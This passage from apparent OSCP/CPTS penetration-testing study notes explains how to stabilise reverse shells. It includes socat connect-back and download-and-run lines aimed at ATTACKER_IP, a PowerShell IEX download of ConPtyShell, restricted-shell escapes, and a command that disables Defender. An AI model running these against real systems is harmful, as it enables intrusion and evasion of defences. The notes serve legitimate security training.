tty            # "not a tty" = dumb shell · "/dev/pts/0" = you have a PTY
```

### Pick a method

|Situation|Method|Result|
|---|---|---|
|Linux target, any shell|**pwncat-cs** as the listener|Fully automatic upgrade|
|Linux target, **Python** present|**Python PTY + stty** (the classic)|Full TTY|
|Linux target, no Python|**`script`** + stty|Full TTY|
|socat on target (or you can upload it)|**socat**|Best possible TTY|
|Just need arrow keys/history (any OS)|**rlwrap** on your listener|Partial, but works everywhere|
|**Windows** target|rlwrap · **ConPtyShell** · evil-winrm|See Windows below|

---

### Method 1 — pwncat (automatic)

Use **pwncat-cs** as your listener instead of `nc`, and it upgrades the shell for you on connect.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
pipx install pwncat-cs          # once
pwncat-cs -lp 4444              # instead of: nc -lvnp 4444
#   Ctrl+D switches between the remote shell and pwncat's own prompt (upload/download etc.)
```

Linux targets only. If it misbehaves, fall back to Method 2.

---

### Method 2 — Python PTY + stty (the classic, memorise this)

Five steps. The thing that trips everyone up: **steps 1, 4 and 5 run in the reverse shell; step 3 runs on YOUR machine.**

```
STEP 1  (in the reverse shell)   spawn a PTY
STEP 2  (in the reverse shell)   press Ctrl+Z          → drops you back to YOUR terminal
STEP 3  (on YOUR machine)        stty raw -echo; fg    → returns you to the shell
STEP 4  (in the reverse shell)   reset / set TERM
STEP 5  (in the reverse shell)   set the window size
```

**Step 1 — spawn a PTY** (try in this order until one works):

```bash
# ── TARGET MACHINE (in the reverse shell) ─────────────────────
python3 -c 'import pty; pty.spawn("/bin/bash")'
python -c 'import pty; pty.spawn("/bin/bash")'          # older boxes: Python 2
python2 -c 'import pty; pty.spawn("/bin/bash")'
#   which python python3 python2      ← check what exists first
```

The prompt changes to a normal `user@host:~$`. You now have a PTY, but Ctrl+C would **still** kill it — keep going.

**Step 2 — suspend it:** press **Ctrl+Z**. You're back on your own Kali prompt; the shell is paused in the background.

**Step 3 — on YOUR machine:**

```bash
# ── ATTACKER MACHINE (your own terminal, after Ctrl+Z) ────────
stty raw -echo; fg
#   screen may look blank or not echo — that's expected, keep going
```

|Part|Does|
|---|---|
|`stty raw`|Your terminal stops interpreting keys itself and sends **everything** (Ctrl+C, arrows, Tab) to the remote shell|
|`-echo`|Your terminal stops printing what you type — the remote shell does that now, so you don't see everything twice|
|`fg`|Brings the paused reverse shell back to the foreground|

> **Type it on one line, exactly as shown** (`stty raw -echo; fg`). Kali's default shell is **zsh**; running the two parts separately there can leave your terminal stuck in raw mode.

**Step 4 — fix the terminal type** (press **Enter** once first if the screen is blank):

```bash
# ── TARGET MACHINE (back in the shell) ────────────────────────
export TERM=xterm-256color        # or: export TERM=xterm
export SHELL=/bin/bash
reset                             # optional: redraws a messed-up screen (if it asks "Terminal type?" → xterm)
```

`TERM` tells programs what kind of terminal you have — without it, `clear`, `nano` and `vim` misbehave.

**Step 5 — fix the window size** so full-screen programs and long lines display correctly:

```bash
# ── ATTACKER MACHINE — open a NEW local tab and check your size ─
stty size                         # e.g. "38 116"  = 38 rows, 116 columns

# ── TARGET MACHINE ────────────────────────────────────────────
stty rows 38 columns 116          # use YOUR numbers
```

**Check it worked:** `tty` shows `/dev/pts/N`, arrow keys and Tab work, and **Ctrl+C cancels a command without killing the shell** (test with `sleep 10` then Ctrl+C).

> **After the shell ends**, your own terminal may still be in raw mode (no echo, weird line breaks). Type `reset` and press Enter — even if you can't see what you're typing.

> **Broken PATH** (commands "not found" that should exist)? `export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`

---

### Method 3 — no Python: other ways to get a PTY

Replace **Step 1** of Method 2 with one of these, then do Steps 2–5 the same way.

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
script -qc /bin/bash /dev/null          # util-linux 'script' — present on almost every Linux → REAL PTY
script /dev/null -c bash                # same, other argument order (some versions want this)
```

> `script` normally records a terminal session to a file; pointing it at `/dev/null` just gives you its PTY without saving anything.

**Other ways to start a shell** (HTB lists these). They start a new `sh`/`bash` but give **no PTY**, so they don't replace Step 1. Use them to get **out of a restricted shell** (rbash, a menu, a limited app) or when a sudo/SUID binary lets you run one of them (privesc → [[linux]] GTFOBins):

|Have|Command|
|---|---|
|sh/bash|`/bin/sh -i` (interactive prompt; "no job control" is normal)|
|perl|`perl -e 'exec "/bin/sh";'`|
|ruby|`ruby -e 'exec "/bin/sh"'`|
|lua|`lua -e 'os.execute("/bin/sh")'`|
|awk|`awk 'BEGIN {system("/bin/sh")}'`|
|find|`find . -exec /bin/sh \; -quit`|
|vim|`vim -c ':!/bin/sh'` · or inside vim: `:set shell=/bin/sh` then `:shell`|

> HTB writes some of these as `perl: exec "/bin/sh";` / `ruby: exec "/bin/sh"`: that's the line **inside a script file**. From the command line use the `-e` forms above.

---

### Method 4 — socat (the most stable shell)

socat creates a full TTY directly, with no stty steps. It needs socat **on the target** — often missing, so upload a static binary.

```bash
# ── ATTACKER MACHINE — listener ───────────────────────────────
socat file:`tty`,raw,echo=0 tcp-listen:4444

# ── TARGET MACHINE — connect back ─────────────────────────────
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444
```

No socat on the target? Get a **static** build (runs without libraries) onto it first:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# download a static socat binary in advance (e.g. from the andrew-d/static-binaries GitHub repo), then:
python3 -m http.server 8000

# ── TARGET MACHINE ────────────────────────────────────────────
wget http://ATTACKER_IP:8000/socat -O /tmp/socat && chmod +x /tmp/socat
/tmp/socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444
```

Transfer methods → [[file_transfers]].

> **Best practice:** use your first dumb shell to fire a **second, socat** shell — then you have a stable one and a spare.

---

### Method 5 — rlwrap (arrow keys + history, any OS)

`rlwrap` adds history and arrow-key editing to **your listener**. It's not a real TTY (Ctrl+C still kills the shell; `su`/`sudo` may still fail), but it works on **any** target, including Windows.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo apt install rlwrap
rlwrap nc -lvnp 4444              # use this as your listener
rlwrap -cAr nc -lvnp 4444         # + filename completion, better handling of prompts
```

---

### Windows shells

The Linux PTY tricks **don't exist on Windows**. Options, from easiest to best:

|Option|How|You get|
|---|---|---|
|**rlwrap**|`rlwrap nc -lvnp 4444`|History + arrows; Ctrl+C still kills it|
|**evil-winrm**|Once you have creds and WinRM (5985) is open → [[enumeration]] (WinRM)|Proper PowerShell session with upload/download|
|**ConPtyShell**|Below|Fully interactive console (Ctrl+C, Tab, arrows)|

**ConPtyShell** — a fully interactive Windows reverse shell (Windows 10 / Server 2019 and newer):

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# get Invoke-ConPtyShell.ps1 in advance (antonioCoco/ConPtyShell on GitHub) and serve it:
python3 -m http.server 8000
stty raw -echo; (stty size; cat) | nc -lvnp 3001     # special listener: sends your terminal size first
```

```powershell
# ── TARGET MACHINE (PowerShell, from your existing shell) ─────
IEX(IWR http://ATTACKER_IP:8000/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell ATTACKER_IP 3001
```

> Defender often flags it — if it's blocked, stick with rlwrap or evil-winrm. When you exit, type `reset` in your terminal.

---

### Shell → Meterpreter

What to do once you have it (hashdump, migrate, local exploits) → [[metasploit_post]].

⚠️ **OSCP: one-use Metasploit** — keep plain shells unless this is your Metasploit machine.

```bash
# ── ATTACKER MACHINE (msfconsole, shell caught by multi/handler) ─
use post/multi/manage/shell_to_meterpreter
set SESSION <id>
run
#   quick version: sessions -u <id>
```

### From Meterpreter — PTY shell

The Ctrl+Z / `stty raw -echo; fg` trick **doesn't work inside Meterpreter**: msfconsole owns your terminal, so Ctrl+Z only asks `Background channel?`, and `stty`/`fg` aren't Meterpreter commands. You don't need it. A PTY shell is enough for `su`, `sudo`, scripts and tools:

```bash
# ── meterpreter > ─────────────────────────────────────────────
shell -t                                                   # shell with a PTY (if supported)
#   or:
shell
python3 -c 'import pty; pty.spawn("/bin/bash")'            # python2 / python on old boxes
```

> Use Meterpreter's own `upload` / `download` for files. Back to `meterpreter >`: `exit`, or Ctrl+Z → `y`. Avoid Ctrl+C in this shell, since it can kill the channel.

---

### Upgrade — at a glance

```bash
# Linux, Python present (the one to memorise)
python3 -c 'import pty; pty.spawn("/bin/bash")'    # TARGET
# Ctrl+Z                                              # TARGET → drops to your box
stty raw -echo; fg                                   # YOUR BOX (one line)
export TERM=xterm-256color                           # TARGET (press Enter first if blank)
stty rows <r> columns <c>                            # TARGET — numbers from `stty size` on your box

# No Python
script -qc /bin/bash /dev/null                       # TARGET, then the same Ctrl+Z / stty steps

# Terminal broken after exiting?
reset                                                # YOUR BOX
```

---

## Troubleshooting

|Symptom|Likely cause|Fix|
|---|---|---|
|Listener shows nothing at all|Payload aimed at the wrong IP (target's subnet / your `eth0`)|`ip addr show tun0` → use that IP|
|Connects then dies instantly / "returns 0"|`sh` ran a bash-only `/dev/tcp` payload, **or** PHP fd-3 socket wasn't 3|Wrap: `bash -c '…'`; for PHP use the `proc_open` form or a webshell pivot|
|`bash: /dev/tcp/…: No such file`|`/bin/sh` is dash, not bash|`bash -c 'bash -i >& /dev/tcp/…'`|
|Payload through `?cmd=` does nothing / partial|URL not encoded (`&`,space,`>&` eaten)|`curl -G … --data-urlencode "cmd=…"`|
|Uploaded file prints as text instead of running|CLI form in a file, or wrong extension|File needs `<?php … ?>`; use `.phtml`/`.php5` if `.php` blocked|
|`nc -e` → `invalid option -- 'e'`|OpenBSD netcat (no `-e`)|mkfifo + nc one-liner|
|Nothing connects on 4444, other ports fine|Egress filtering|Listen on **443 / 80 / 8080**|
|Shell is dumb (no tab, Ctrl-C kills it)|Not a real TTY yet|Upgrade it (Method 2: python PTY → Ctrl+Z → `stty raw -echo; fg`)|
|`python: command not found` while upgrading|No Python (or only `python3`/`python2`)|`which python3 python2`; or `script -qc /bin/bash /dev/null`|
|After `stty raw -echo; fg` the screen is blank|Normal — the shell is waiting|Press Enter, then `export TERM=xterm`|
|Your own terminal is broken after the shell closes|Still in raw mode|Type `reset` + Enter (even if you can't see it)|
|`vim`/`nano` garbled, lines wrap wrongly|`TERM` / window size not set|`export TERM=xterm-256color` · `stty rows R columns C`|
|`sudo -l`/`su` says auth failure with right password|No TTY|Stabilise first|
|`stty: Unknown command` / `fg: current: no such job` (in Meterpreter)|Ctrl+Z trick doesn't work through Meterpreter|Not needed: `shell -t` or `shell` + python pty → [[#From Meterpreter — PTY shell]]|
|Windows one-liner silently fails|Defender/AMSI blocked it|`nc.exe -e cmd`, msfvenom `.exe`, or `-EncodedCommand`. Already admin → `Set-MpPreference -DisableRealtimeMonitoring $true`|
|Pasting into an RDP session (Pwnbox) does nothing or mangles the command|The browser/RDP clipboard is unreliable|Paste into **Notepad** on the target first, then copy from there into cmd/PowerShell|
|Reverse shell won't route (pivot/CPTS)|Target can't reach your `tun0` through the proxy|Bind shell + `proxychains`, or catch on the pivot host|

---

## Exam Tips (CPTS / OSCP)

- **Your IP is `tun0`** — not the target's subnet, not `eth0`. The single most common reason a shell never lands.
- **Listener first, every time.**
- **`bash -c '…'` wrapper by default** — the bare `/dev/tcp` one-liner dies whenever `sh` (dash) runs it.
- **OpenBSD nc has no `-e`** — use mkfifo. `nc -h` tells you which variant you have.
- **Already have a webshell? Pivot straight to a reverse shell** through `?cmd=` with `--data-urlencode` — don't fiddle with PHP reverse-shell files.
- **In a file `<?php ?>`, on the CLI `php -r`** — never paste one into the other.
- **Port 4444 blocked? Try 443 / 80.**
- **Find the real webroot in the server config** before writing a shell — defaults vary by distro and install method.
- **Stageless + netcat (and msfvenom is fine)** keeps your one Metasploit use for when you truly need it (OSCP).
- **Upgrade before `sudo -l`/`su`** — they need a real TTY. Memorise: python PTY → Ctrl+Z → `stty raw -echo; fg` → `export TERM=xterm` → `stty rows/columns`.
- **CPTS pivots:** a reverse shell may not route back through a SOCKS proxy — think bind shell + `proxychains`, or catch on the pivot.
- **Track every shell/file you drop** — remove them at the end and list them in the report.
- **Target has an unusual interpreter?** Search the InternalAllTheThings reverse shell cheatsheet for it before giving up.